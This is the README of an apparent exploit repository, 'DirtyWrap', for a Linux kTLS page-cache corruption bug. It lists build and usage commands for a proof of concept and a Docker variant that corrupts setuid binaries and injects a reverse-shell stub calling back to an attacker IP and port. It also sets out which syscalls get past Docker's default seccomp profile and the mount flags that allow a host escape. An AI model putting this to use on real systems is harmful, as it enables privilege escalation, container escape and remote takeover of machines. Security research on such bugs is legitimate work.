# DirtyWrap

Page-cache corruption via the Linux kTLS software send path (`sk_msg_clone()`
copy-cursor bug). C port of the original `DirtyWrap.py`, plus a container-escape
variant.

## Files

| File | What it is |
|---|---|
| `DirtyWrap.py` | Original Python proof of concept |
| `DirtyWrap.c` | Direct C port, static binary |
| `DirtyWrapDocker.c` | Container variant: corrupts a setuid binary and injects a reverse-shell stub |

## Build

GitHub Actions (`.github/workflows/build.yml`) builds both statically and uploads
them as the `dirtywrap-static-binaries` artifact on every push/PR.

Locally:

```sh
gcc -static -O2 -Wall -Wextra -pthread -o DirtyWrap DirtyWrap.c
gcc -static -O2 -Wall -Wextra -pthread -o DirtyWrapDocker DirtyWrapDocker.c
```

## Usage

```sh
./DirtyWrap
./DirtyWrapDocker [target] [attacker_ip] [attacker_port]
```

With no target argument, `DirtyWrapDocker` auto-discovers and prints every
reachable setuid ELF, tagging each `[HOST]` (bind-mounted from the host) or
`[container]` (part of the image). It prefers a `[HOST]` target; if none exists
it falls back to an image-local binary and says so explicitly. IP/port can also
be set with `ATTACKER_IP` / `ATTACKER_PORT`.

Defaults: `127.0.0.1:4444`; original fallback target `/host/usr/bin/su`.

## What is reachable inside a *default* Docker container

Verified against Docker's default seccomp profile and mount behaviour:

- **Allowed:** `splice`, `vmsplice`, `setsockopt`, `socketpair(AF_UNIX)`,
  `socket(AF_INET)`, `send`/`recv`, `pause` — the whole corruption primitive
  works under the default seccomp profile.
- **Blocked:** `unshare` (needs `CAP_SYS_ADMIN`), which the original
  `aa-exec ... unshare -Urn` module-autoload trick relies on. In a default
  container that step silently fails, so **`tls.ko` must already be loaded on
  the host** (common on hosts doing kTLS). `setsockopt(SOL_TCP, TCP_ULP)` then
  fails with `ENOPROTOOPT` if it is not.
- **Default bind mounts:** only `/etc/hosts`, `/etc/hostname`,
  `/etc/resolv.conf`. None are executables, so they are not useful targets.
- **No host root filesystem by default.** The only setuid binaries reachable
  are the image's own (`/usr/bin/su`, `sudo`, `mount`, `passwd`, `pkexec`,
  `chfn`, `chsh`, ...). Corrupting those escalates to root *inside the
  container*, not to the host.

For a genuine host escape you must add one of:

```sh
docker run -v /usr/bin/su:/host/usr/bin/su:ro ...        # host setuid binary
docker run -v /:/host:ro ...                             # whole host root
docker run --pid=host ...                                # /proc/1/root is host
```

The reverse-shell callback IP/port must be reachable **from the host**, since
the stub executes in the host's namespace. The corruption is not written to
disk — a cache drop or ordinary eviction restores the original file.

For authorized testing only.
